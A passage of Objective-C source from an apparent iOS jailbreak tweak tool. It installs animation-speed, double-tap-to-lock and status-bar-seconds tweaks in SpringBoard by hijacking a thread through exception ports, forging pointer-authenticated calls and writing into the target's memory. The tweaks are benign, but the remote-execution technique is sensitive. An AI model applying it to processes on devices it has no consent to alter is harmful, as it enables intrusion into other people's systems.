                    buffer + offsets[index], 0, 0, 0, &keyObject, logger,
                    error) || !keyObject) {
                if (error && !*error) *error = RCError(180,
                    [NSString stringWithFormat:
                        @"key string creation failed for %s",
                        keys[index]]);
                return NO;
            }
            uint64_t original = 0;
            if (!RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    animSettings, "valueForKeyPath:", 1, keyObject, 0, 0, 0,
                    &original, logger, error)) return NO;
            if (!original) {
                ++skipped;
                RC_ANIM_CHECKIN();
                continue;
            }
            uint64_t originalString = 0, originalDecimal = 0, divided = 0;
            if (!RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    original, "stringValue", 0, 0, 0, 0, 0,
                    &originalString, logger, error) ||
                !originalString ||
                !RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    decimalClass, "decimalNumberWithString:", 1,
                    originalString, 0, 0, 0, &originalDecimal, logger,
                    error) ||
                !originalDecimal ||
                !RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    originalDecimal, "decimalNumberByDividingBy:", 1,
                    speedDecimal, 0, 0, 0, &divided, logger, error) ||
                !divided ||
                !RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    animSettings, "setValue:forKeyPath:", 2, divided,
                    keyObject, 0, 0, NULL, logger, error)) {
                if (error && !*error) *error = RCError(181,
                    [NSString stringWithFormat:
                        @"animation speed update failed for %s",
                        keys[index]]);
                return NO;
            }
            ++applied;
            RC_ANIM_CHECKIN();
        }
    }
#undef RC_ANIM_CHECKIN
    if (progress) progress(2);
    RCLog(logger,
        @"RC DUO ANIM_SPEED PASS enabled=1 open=%.2f close=%.2f sync_home=%d applied=%u skipped=%u anim_settings=0x%016llx",
        openSpeed, closeSpeed, syncHome ? 1 : 0, applied, skipped,
        animSettings);
    if (progress) progress(3);
    return YES;
}

/*
 * Desktop-only double-tap-to-lock, adapted from Terminus/Cyanide's
 * darksword_tweak_double_tap_to_lock_in_session (GPL-3.0).  A transparent
 * catcher view is placed behind each home-page icon list, with a two-tap
 * recognizer whose target is SpringBoard.sharedApplication and whose action
 * is _simulateLockButtonPress.  Icons stay above the catcher and keep
 * receiving their own touches; only wallpaper/empty-area double taps reach it.
 *
 * These are remote objc_msgSend calls made through the already-established
 * RemoteCall session.  UIView bounds/frame are transferred as boxed NSValue
 * objects via KVC, so no CGRect register/return ABI extension is required.
 */
static const uint64_t kRCDuoDoubleTapLockCatcherTag = UINT64_C(0x44544C4B);

typedef struct {
    RCDuoPACSigner *signer;
    uint64_t targetThread;
    uint64_t targetOriginalOptions;
    mach_port_t exceptionPort;
    RCDuoExceptionMessage *pending;
    BOOL *pendingActive;
    uint64_t objcMsgSend;
    krw_log_block_t logger;
    NSError * __autoreleasing *error;
} RCDuoMessageContext;

static BOOL RCDuoCtxSend(RCDuoMessageContext *context, uint64_t receiver,
                         const char *selector, uint64_t *result,
                         NSUInteger argumentCount, ...) {
    if (argumentCount > 4) return NO;
    uint64_t args[4] = {0};
    va_list arguments;
    va_start(arguments, argumentCount);
    for (NSUInteger index = 0; index < argumentCount; ++index) {
        args[index] = va_arg(arguments, uint64_t);
    }
    va_end(arguments);
    return RCDuoRemoteMessage(context->signer, context->targetThread,
        context->targetOriginalOptions, context->exceptionPort,
        context->pending, context->pendingActive, context->objcMsgSend,
        receiver, selector, argumentCount, args[0], args[1], args[2],
        args[3], result, context->logger, context->error);
}

static BOOL RCDuoCtxResponds(RCDuoMessageContext *context, uint64_t object,
                             const char *selectorName) {
    uint64_t selector = RCDuoSelector(context->signer, selectorName);
    uint64_t answer = 0;
    if (!object || !selector ||
        !RCDuoCtxSend(context, object, "respondsToSelector:", &answer, 1,
                      selector)) return NO;
    return (answer & 0xff) != 0;
}

static BOOL RCDuoInstallDoubleTapLock(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                       "difftime");
    uint64_t runLoopFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CFRunLoopRunInMode");
    void *runLoopModeSymbol = dlsym(RTLD_DEFAULT,
                                    "kCFRunLoopDefaultMode");
    uint64_t runLoopMode = runLoopModeSymbol ?
        *(uint64_t *)runLoopModeSymbol : 0;
    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t tapClass = RCDuoClass(signer, "UITapGestureRecognizer");
    uint64_t viewClass = RCDuoClass(signer, "UIView");
    uint64_t localObjcGetClass =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_getClass");
    uint64_t localSelRegister =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "sel_registerName");
    uint64_t remoteObjcGetClass = 0, remoteSelRegister = 0;
    if (!objcMsgSend || !mallocFn || !setjmpFn || !difftimeFn ||
        !runLoopFn || !runLoopMode || !stringClass || !tapClass ||
        !viewClass || !localObjcGetClass || !localSelRegister) {
        if (error) *error = RCError(172,
            @"double-tap lock runtime prerequisites are unavailable");
        return NO;
    }
    if (!RCDuoTranslateSharedCacheAddress(signer, localObjcGetClass, NO,
            &remoteObjcGetClass, error, @"objc_getClass") ||
        !RCDuoTranslateSharedCacheAddress(signer, localSelRegister, NO,
            &remoteSelRegister, error, @"sel_registerName") ||
        !RCDuoTranslateSharedCacheAddress(signer, runLoopMode, NO,
            &runLoopMode, error, @"kCFRunLoopDefaultMode")) {
        return NO;
    }

    RCDuoMessageContext context = {
        .signer = signer,
        .targetThread = targetThread,
        .targetOriginalOptions = targetOriginalOptions,
        .exceptionPort = exceptionPort,
        .pending = pending,
        .pendingActive = pendingActive,
        .objcMsgSend = objcMsgSend,
        .logger = logger,
        .error = error,
    };

    /* The animation walk may have finished its last periodic check-in just
     * before this stage. Reset the watchdog window once more before the
     * double-tap setup starts its own series of exception round trips. */
    if (!RCDuoRemotePhasePause(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, 1, difftimeFn, runLoopFn, runLoopMode,
            logger, error, @"double-tap-checkin-start")) return NO;

    /* Put the two KVC keys in SpringBoard-owned memory; NSString's
     * stringWithUTF8String: cannot dereference a pointer from our address
     * space.  Reuse the same malloc + setjmp register-spill mechanism that
     * the animation key table uses. */
    char table[80] = {0};
    size_t length = 0;
    size_t offsetBounds = length;
    memcpy(table + length, "bounds", sizeof("bounds"));
    length += sizeof("bounds");
    size_t offsetFrame = length;
    memcpy(table + length, "frame", sizeof("frame"));
    length += sizeof("frame");
    size_t offsetSpringBoardClass = length;
    memcpy(table + length, "SpringBoard", sizeof("SpringBoard"));
    length += sizeof("SpringBoard");
    size_t offsetIconControllerClass = length;
    memcpy(table + length, "SBIconController",
           sizeof("SBIconController"));
    length += sizeof("SBIconController");
    size_t offsetLockSelector = length;
    memcpy(table + length, "_simulateLockButtonPress",
           sizeof("_simulateLockButtonPress"));
    length += sizeof("_simulateLockButtonPress");
    if (length > 80 || length > sizeof(table)) return NO;

    uint64_t dispatchArguments[8] = {0};
    uint64_t buffer = 0;
    dispatchArguments[0] = 0x100;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn,
            dispatchArguments, 1, NULL, 0, &buffer, logger, error,
            @"double-tap-key-buffer") || !buffer) return NO;
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, buffer, table, length,
            logger, error, @"double-tap-key-spill")) return NO;
    uint64_t boundsKey = 0, frameKey = 0;
    if (!RCDuoCtxSend(&context, stringClass, "stringWithUTF8String:",
            &boundsKey, 1, buffer + offsetBounds) ||
        !RCDuoCtxSend(&context, stringClass, "stringWithUTF8String:",
            &frameKey, 1, buffer + offsetFrame) || !boundsKey || !frameKey) {
        return NO;
    }

    /* SpringBoard and SBIconController are private classes in SpringBoard's
     * own image, so objc_getClass in this process cannot see them.  Ask the
     * target process to resolve the classes and private selector against its
     * own loaded Objective-C runtime. */
    uint64_t sbClass = 0, iconControllerClass = 0, lockSelector = 0;
    dispatchArguments[0] = buffer + offsetSpringBoardClass;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, remoteObjcGetClass,
            dispatchArguments, 1, NULL, 0, &sbClass, logger, error,
            @"double-tap-class-SpringBoard") || !sbClass) return NO;
    dispatchArguments[0] = buffer + offsetIconControllerClass;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, remoteObjcGetClass,
            dispatchArguments, 1, NULL, 0, &iconControllerClass, logger,
            error, @"double-tap-class-SBIconController") ||
        !iconControllerClass) return NO;
    dispatchArguments[0] = buffer + offsetLockSelector;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, remoteSelRegister,
            dispatchArguments, 1, NULL, 0, &lockSelector, logger, error,
            @"double-tap-selector-lock") || !lockSelector) return NO;

    uint64_t springBoard = 0, controller = 0, manager = 0;
    uint64_t rootFolderController = 0;
    if (!RCDuoCtxSend(&context, sbClass, "sharedApplication",
            &springBoard, 0) ||
        !RCDuoCtxSend(&context, iconControllerClass, "sharedInstance",
            &controller, 0) || !springBoard || !controller ||
        !RCDuoCtxResponds(&context, controller, "iconManager") ||
        !RCDuoCtxSend(&context, controller, "iconManager", &manager, 0) ||
        !manager ||
        !RCDuoCtxResponds(&context, manager, "rootFolderController") ||
        !RCDuoCtxSend(&context, manager, "rootFolderController",
            &rootFolderController, 0) || !rootFolderController) {
        if (error && !*error) *error = RCError(172,
            @"double-tap lock could not locate the home-screen icon controller");
        return NO;
    }
    RCLog(logger,
        @"RC DUO TWEAK double_tap_lock springboard=0x%016llx icon_controller=0x%016llx root_folder=0x%016llx",
        springBoard, controller, rootFolderController);

    uint64_t parents[32] = {0};
    NSUInteger parentCount = 0;
    BOOL hasListCount = RCDuoCtxResponds(&context, rootFolderController,
                                         "iconListViewCount");
    BOOL hasListAtIndex = RCDuoCtxResponds(&context, rootFolderController,
                                           "iconListViewAtIndex:");
    RCLog(logger,
        @"RC DUO TWEAK double_tap_lock discovery count_sel=%d at_index_sel=%d",
        hasListCount, hasListAtIndex);
    if (hasListCount && hasListAtIndex) {
        uint64_t count = 0;
        if (!RCDuoCtxSend(&context, rootFolderController,
                "iconListViewCount", &count, 0)) return NO;
        if (count > 32) count = 32;
        for (uint64_t index = 0; index < count; ++index) {
            uint64_t list = 0;
            if (!RCDuoCtxSend(&context, rootFolderController,
                    "iconListViewAtIndex:", &list, 1, index)) return NO;
            if (list) parents[parentCount++] = list;
        }
    }
    if (!parentCount) {
        const char *arraySelectors[] = {
            "iconListViews", "visibleIconListViews", NULL,
        };
        for (NSUInteger which = 0; arraySelectors[which] && !parentCount;
             ++which) {
            if (!RCDuoCtxResponds(&context, rootFolderController,
                    arraySelectors[which])) continue;
            uint64_t array = 0, count = 0;
            if (!RCDuoCtxSend(&context, rootFolderController,
                    arraySelectors[which], &array, 0) || !array ||
                !RCDuoCtxSend(&context, array, "count", &count, 0)) {
                return NO;
            }
            if (count > 32) count = 32;
            for (uint64_t index = 0; index < count; ++index) {
                uint64_t list = 0;
                if (!RCDuoCtxSend(&context, array, "objectAtIndex:", &list,
                        1, index)) return NO;
                if (list) parents[parentCount++] = list;
            }
        }
    }
    if (!parentCount) {
        if (error) *error = RCError(172,
            @"double-tap lock found no home-screen icon list views");
        RCLog(logger,
            @"RC DUO TWEAK double_tap_lock stage=no-lists count_sel=%d at_index_sel=%d",
            hasListCount, hasListAtIndex);
        return NO;
    }
    RCLog(logger, @"RC DUO TWEAK double_tap_lock parents=%lu",
        (unsigned long)parentCount);

    NSUInteger installed = 0, present = 0;
    for (NSUInteger parentIndex = 0; parentIndex < parentCount;
         ++parentIndex) {
        uint64_t parent = parents[parentIndex];
        uint64_t catcher = 0;
        if (!RCDuoCtxSend(&context, viewClass, "alloc", &catcher, 0) ||
            !catcher ||
            !RCDuoCtxSend(&context, catcher, "init", &catcher, 0) ||
            !catcher) return NO;
        uint64_t boundsValue = 0;
        if (!RCDuoCtxSend(&context, parent, "valueForKey:", &boundsValue, 1,
                boundsKey) || !boundsValue ||
            !RCDuoCtxSend(&context, catcher, "setValue:forKey:", NULL, 2,
                boundsValue, frameKey) ||
            !RCDuoCtxSend(&context, catcher, "setAutoresizingMask:", NULL, 1,
                (1u << 1) | (1u << 4)) ||
            !RCDuoCtxSend(&context, catcher, "setUserInteractionEnabled:",
                NULL, 1, 1) ||
            !RCDuoCtxSend(&context, catcher, "setTag:", NULL, 1,
                kRCDuoDoubleTapLockCatcherTag) ||
            !RCDuoCtxSend(&context, parent, "insertSubview:atIndex:", NULL,
                2, catcher, 0)) {
            RCLog(logger,
                @"RC DUO TWEAK double_tap_lock stage=catcher-failed parent=%lu pointer=0x%016llx catcher=0x%016llx bounds=0x%016llx",
                (unsigned long)parentIndex, parent, catcher, boundsValue);
            return NO;
        }

        uint64_t recognizer = 0;
        if (!RCDuoCtxSend(&context, tapClass, "alloc", &recognizer, 0) ||
            !recognizer ||
            !RCDuoCtxSend(&context, recognizer, "initWithTarget:action:",
                &recognizer, 2, springBoard, lockSelector) || !recognizer ||
            !RCDuoCtxSend(&context, recognizer, "setNumberOfTapsRequired:",
                NULL, 1, 2) ||
            !RCDuoCtxSend(&context, recognizer, "setCancelsTouchesInView:",
                NULL, 1, 0) ||
            !RCDuoCtxSend(&context, recognizer, "setDelaysTouchesBegan:",
                NULL, 1, 0) ||
            !RCDuoCtxSend(&context, catcher, "addGestureRecognizer:", NULL,
                1, recognizer)) {
            RCLog(logger,
                @"RC DUO TWEAK double_tap_lock stage=gesture-failed parent=%lu recognizer=0x%016llx",
                (unsigned long)parentIndex, recognizer);
            return NO;
        }
        ++installed;
        RCLog(logger,
            @"RC DUO TWEAK double_tap_lock parent=%lu installed catcher=0x%016llx recognizer=0x%016llx",
            (unsigned long)parentIndex, catcher, recognizer);
        if (!RCDuoRemotePhasePause(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, 1, difftimeFn, runLoopFn,
                runLoopMode, logger, error,
                [NSString stringWithFormat:@"double-tap-checkin-%lu",
                    (unsigned long)parentIndex])) return NO;
    }
    RCLog(logger,
        @"RC DUO TWEAK double_tap_lock=%@ lists=%lu installed=%lu already=%lu action=_simulateLockButtonPress",
        (installed || present) ? @"PASS" : @"FAIL",
        (unsigned long)parentCount, (unsigned long)installed,
        (unsigned long)present);
    if (!installed && !present) {
        if (error) *error = RCError(172,
            @"double-tap lock installed no home-screen catchers");
        return NO;
    }
    return YES;
}

/*
 * Native status-bar seconds, adapted from SecondsHUD/SecondsClock's idea of
 * showing seconds in the SpringBoard clock, but installed through the
 * already-established RemoteCall session.  SBStatusBarStateAggregator owns
 * the two NSDateFormatter instances that feed the real status-bar clock and
 * the -_updateTimeItems method.  Append :ss to both formats and schedule a
 * one-second NSTimer on SpringBoard's main run loop.
 *
 * On iOS 27.2 the aggregator is the weak `_stateAggregator` ivar of
 * SBStatusBarStateProvider (exposed through SpringBoard's
 * mainStatusBarStateProvider), not a SBStatusBarStateAggregator sharedInstance.
 * The old `_timeItemTimer` ivar no longer exists; the timer is retained with
 * an associated object so a later apply can invalidate and replace it.
 */
static BOOL RCDuoInstallStatusBarSeconds(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                       "difftime");
    uint64_t runLoopRunFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CFRunLoopRunInMode");
    uint64_t localObjcGetClass =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_getClass");
    uint64_t localClassGetInstanceVariable =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                   "class_getInstanceVariable");
    uint64_t localObjectGetIvar =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "object_getIvar");
    uint64_t localGetAssociatedObject =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_getAssociatedObject");
    uint64_t localSetAssociatedObject =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_setAssociatedObject");
    void *defaultModeSymbol = dlsym(RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    uint64_t defaultRunLoopMode = defaultModeSymbol ?
        *(uint64_t *)defaultModeSymbol : 0;
    void *commonModesSymbol = dlsym(RTLD_DEFAULT, "NSRunLoopCommonModes");
    uint64_t commonModes = commonModesSymbol ?
        *(uint64_t *)commonModesSymbol : 0;
    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t dateClass = RCDuoClass(signer, "NSDate");
    uint64_t timerClass = RCDuoClass(signer, "NSTimer");
    uint64_t runLoopClass = RCDuoClass(signer, "NSRunLoop");
    uint64_t remoteObjcGetClass = 0;
    uint64_t remoteClassGetInstanceVariable = 0;
    uint64_t remoteObjectGetIvar = 0;
    uint64_t remoteGetAssociatedObject = 0;
    uint64_t remoteSetAssociatedObject = 0;
    if (!objcMsgSend || !mallocFn || !setjmpFn || !difftimeFn ||
        !runLoopRunFn || !localObjcGetClass ||
        !localClassGetInstanceVariable || !localObjectGetIvar ||
        !localGetAssociatedObject || !localSetAssociatedObject ||
        !defaultRunLoopMode || !stringClass || !dateClass || !timerClass ||
        !runLoopClass ||
        !RCDuoTranslateSharedCacheAddress(signer, localObjcGetClass, NO,
            &remoteObjcGetClass, error, @"objc_getClass") ||
        !RCDuoTranslateSharedCacheAddress(signer, localClassGetInstanceVariable,
            NO, &remoteClassGetInstanceVariable, error,
            @"class_getInstanceVariable") ||
        !RCDuoTranslateSharedCacheAddress(signer, localObjectGetIvar, NO,
            &remoteObjectGetIvar, error, @"object_getIvar") ||
        !RCDuoTranslateSharedCacheAddress(signer, localGetAssociatedObject, NO,
            &remoteGetAssociatedObject, error,
            @"objc_getAssociatedObject") ||
        !RCDuoTranslateSharedCacheAddress(signer, localSetAssociatedObject, NO,
            &remoteSetAssociatedObject, error,
            @"objc_setAssociatedObject") ||
        !RCDuoTranslateSharedCacheAddress(signer, defaultRunLoopMode, NO,
            &defaultRunLoopMode, error, @"kCFRunLoopDefaultMode")) {
        if (error && !*error) *error = RCError(174,
            @"status-bar seconds runtime prerequisites are unavailable");
        return NO;
    }
    if (commonModes) {
        if (!RCDuoTranslateSharedCacheAddress(signer, commonModes, NO,
                &commonModes, error, @"NSRunLoopCommonModes")) return NO;
    } else {
        commonModes = defaultRunLoopMode;
    }

    RCDuoMessageContext context = {
        .signer = signer,
        .targetThread = targetThread,
        .targetOriginalOptions = targetOriginalOptions,
        .exceptionPort = exceptionPort,
        .pending = pending,
        .pendingActive = pendingActive,
        .objcMsgSend = objcMsgSend,
        .logger = logger,
        .error = error,
    };

    if (!RCDuoRemotePhasePause(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, 1, difftimeFn, runLoopRunFn,
            defaultRunLoopMode, logger, error,
            @"seconds-checkin-start")) return NO;

    char table[400] = {0};
    size_t length = 0;
    size_t offsetLongFormatter = length;
    memcpy(table + length, "_timeItemDateFormatter",
           sizeof("_timeItemDateFormatter"));
    length += sizeof("_timeItemDateFormatter");
    size_t offsetShortFormatter = length;
    memcpy(table + length, "_shortTimeItemDateFormatter",
           sizeof("_shortTimeItemDateFormatter"));
    length += sizeof("_shortTimeItemDateFormatter");
    size_t offsetSeconds = length;
    memcpy(table + length, "ss", sizeof("ss"));
    length += sizeof("ss");
    size_t offsetMinutes = length;
    memcpy(table + length, "mm", sizeof("mm"));
    length += sizeof("mm");
    size_t offsetMinutesSeconds = length;
    memcpy(table + length, "mm:ss", sizeof("mm:ss"));
    length += sizeof("mm:ss");
    size_t offsetSpringBoard = length;
    memcpy(table + length, "SpringBoard", sizeof("SpringBoard"));
    length += sizeof("SpringBoard");
    size_t offsetProviderGetter = length;
    memcpy(table + length, "mainStatusBarStateProvider",
           sizeof("mainStatusBarStateProvider"));
    length += sizeof("mainStatusBarStateProvider");
    size_t offsetProviderIvar = length;
    memcpy(table + length, "_mainStatusBarStateProvider",
           sizeof("_mainStatusBarStateProvider"));
    length += sizeof("_mainStatusBarStateProvider");
    size_t offsetAggregatorGetter = length;
    memcpy(table + length, "statusBarStateAggregator",
           sizeof("statusBarStateAggregator"));
    length += sizeof("statusBarStateAggregator");
    size_t offsetAggregatorIvar = length;
    memcpy(table + length, "_statusBarStateAggregator",
           sizeof("_statusBarStateAggregator"));
    length += sizeof("_statusBarStateAggregator");
    size_t offsetStateAggregatorGetter = length;
    memcpy(table + length, "stateAggregator", sizeof("stateAggregator"));
    length += sizeof("stateAggregator");
    size_t offsetStateAggregatorIvar = length;
    memcpy(table + length, "_stateAggregator", sizeof("_stateAggregator"));
    length += sizeof("_stateAggregator");
    if (length > sizeof(table)) return NO;

    uint64_t dispatchArguments[8] = {0};
    uint64_t buffer = 0;
    dispatchArguments[0] = 0x200;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn,
            dispatchArguments, 1, NULL, 0, &buffer, logger, error,
            @"seconds-key-buffer") || !buffer) return NO;
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, buffer, table, length,
            logger, error, @"seconds-key-spill")) return NO;

    dispatchArguments[0] = buffer + offsetSpringBoard;
    uint64_t springBoardClass = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, remoteObjcGetClass,
            dispatchArguments, 1, NULL, 0, &springBoardClass, logger, error,
            @"seconds-class-SpringBoard") || !springBoardClass) return NO;
    uint64_t application = 0;
    if (!RCDuoCtxSend(&context, springBoardClass, "sharedApplication",
            &application, 0) || !application) return NO;

    uint64_t aggregator = 0;
    uint64_t applicationClass = 0;
    if (!RCDuoCtxSend(&context, application, "class", &applicationClass, 0) ||
        !applicationClass) return NO;

    /* iOS 27 SpringBoard keeps the live aggregator in its own
     * _statusBarStateAggregator ivar.  Older layouts use a getter or the
     * mainStatusBarStateProvider -> stateAggregator chain, so try those
     * without ever calling KVC on an unknown key. */
    uint64_t aggregatorIvar = 0;
    dispatchArguments[0] = applicationClass;
    dispatchArguments[1] = buffer + offsetAggregatorIvar;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive,
            remoteClassGetInstanceVariable, dispatchArguments, 2, NULL, 0,
            &aggregatorIvar, logger, error,
            @"seconds-ivar-statusBarStateAggregator")) return NO;
    if (aggregatorIvar) {
        dispatchArguments[0] = application;
        dispatchArguments[1] = aggregatorIvar;
        if (!RCDuoRemoteDispatch(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                remoteObjectGetIvar, dispatchArguments, 2, NULL, 0,
                &aggregator, logger, error,
                @"seconds-get-statusBarStateAggregator")) return NO;
    }
    if (!aggregator &&
        RCDuoCtxResponds(&context, application, "statusBarStateAggregator") &&
        !RCDuoCtxSend(&context, application, "statusBarStateAggregator",
                      &aggregator, 0)) return NO;

    uint64_t provider = 0;
    if (!aggregator) {
        if (RCDuoCtxResponds(&context, application,
                             "mainStatusBarStateProvider") &&
            !RCDuoCtxSend(&context, application,
                          "mainStatusBarStateProvider", &provider, 0)) {
            return NO;
        }
        if (!provider) {
            uint64_t providerIvar = 0;
            dispatchArguments[0] = applicationClass;
            dispatchArguments[1] = buffer + offsetProviderIvar;
            if (!RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, remoteClassGetInstanceVariable,
                    dispatchArguments, 2, NULL, 0, &providerIvar, logger,
                    error, @"seconds-ivar-mainStatusBarStateProvider")) {
                return NO;
            }
            if (providerIvar) {
                dispatchArguments[0] = application;
                dispatchArguments[1] = providerIvar;
                if (!RCDuoRemoteDispatch(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, remoteObjectGetIvar, dispatchArguments,
                        2, NULL, 0, &provider, logger, error,
                        @"seconds-get-mainStatusBarStateProvider")) return NO;
            }
        }
    }
    if (!aggregator && provider) {
        uint64_t providerClass = 0;
        if (!RCDuoCtxSend(&context, provider, "class", &providerClass, 0) ||
            !providerClass) return NO;
        uint64_t stateAggregatorIvar = 0;
        dispatchArguments[0] = providerClass;
        dispatchArguments[1] = buffer + offsetStateAggregatorIvar;
        if (!RCDuoRemoteDispatch(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                remoteClassGetInstanceVariable, dispatchArguments, 2, NULL, 0,
                &stateAggregatorIvar, logger, error,
                @"seconds-ivar-stateAggregator")) return NO;
        if (stateAggregatorIvar) {
            dispatchArguments[0] = provider;
            dispatchArguments[1] = stateAggregatorIvar;
            if (!RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, remoteObjectGetIvar, dispatchArguments, 2,
                    NULL, 0, &aggregator, logger, error,
                    @"seconds-get-stateAggregator")) return NO;
        }
        if (!aggregator &&
            RCDuoCtxResponds(&context, provider, "stateAggregator") &&
            !RCDuoCtxSend(&context, provider, "stateAggregator",
                          &aggregator, 0)) return NO;
    }
    if (!aggregator) {
        if (error && !*error) *error = RCError(174,
            @"status-bar aggregator was not reachable through SpringBoard's main status provider");
        return NO;
    }
    RCLog(logger,
        @"RC DUO SECONDS aggregator=0x%016llx provider=0x%016llx source=iOS27-stateAggregator",
        aggregator, provider);

    uint64_t longKey = 0, shortKey = 0;
    uint64_t secondsText = 0, minutesText = 0, minutesSecondsText = 0;
    if (!RCDuoCtxSend(&context, stringClass, "stringWithUTF8String:",
            &longKey, 1, buffer + offsetLongFormatter) ||
        !RCDuoCtxSend(&context, stringClass, "stringWithUTF8String:",
            &shortKey, 1, buffer + offsetShortFormatter) ||
        !RCDuoCtxSend(&context, stringClass, "stringWithUTF8String:",
            &secondsText, 1, buffer + offsetSeconds) ||
        !RCDuoCtxSend(&context, stringClass, "stringWithUTF8String:",
            &minutesText, 1, buffer + offsetMinutes) ||
        !RCDuoCtxSend(&context, stringClass, "stringWithUTF8String:",
            &minutesSecondsText, 1, buffer + offsetMinutesSeconds)) {
        return NO;
    }

    uint64_t keys[2] = {longKey, shortKey};
    NSUInteger formatterCount = 0, updatedFormatters = 0;
    NSUInteger alreadySeconds = 0;
    for (NSUInteger index = 0; index < 2; ++index) {
        uint64_t formatter = 0;
        if (!RCDuoCtxSend(&context, aggregator, "valueForKey:", &formatter,
                1, keys[index]) || !formatter) continue;
        ++formatterCount;
        uint64_t format = 0;
        if (!RCDuoCtxSend(&context, formatter, "dateFormat", &format, 0) ||
            !format) continue;
        uint64_t hasSeconds = 0;
        if (!RCDuoCtxSend(&context, format, "containsString:", &hasSeconds,
                1, secondsText)) return NO;
        if (hasSeconds & 0xff) {
            ++alreadySeconds;
            continue;
        }
        uint64_t hasMinutes = 0;
        if (!RCDuoCtxSend(&context, format, "containsString:", &hasMinutes,
                1, minutesText)) return NO;
        if (!(hasMinutes & 0xff)) continue;
        uint64_t newFormat = 0;
        if (!RCDuoCtxSend(&context, format,
                "stringByReplacingOccurrencesOfString:withString:",
                &newFormat, 2, minutesText, minutesSecondsText) ||
            !newFormat ||
            !RCDuoCtxSend(&context, formatter, "setDateFormat:", NULL, 1,
                newFormat)) return NO;
        ++updatedFormatters;
    }
    RCLog(logger,
        @"RC DUO SECONDS formatters=%lu updated=%lu already=%lu",
        (unsigned long)formatterCount, (unsigned long)updatedFormatters,
        (unsigned long)alreadySeconds);
    if (!updatedFormatters && !alreadySeconds) {
        if (error) *error = RCError(174,
            @"no status-bar time formatter accepted the seconds format");
        return NO;
    }

    /* The 27.2 aggregator no longer has a _timeItemTimer ivar.  Retain our
     * one-second timer as an associated object keyed by the stable
     * _updateTimeItems selector so re-applying replaces instead of stacking
     * timers. */
    uint64_t timerSelector = RCDuoSelector(signer, "_updateTimeItems");
    if (!timerSelector) {
        if (error) *error = RCError(174,
            @"status-bar _updateTimeItems selector was unavailable");
        return NO;
    }
    uint64_t associationArguments[2] = {aggregator, timerSelector};
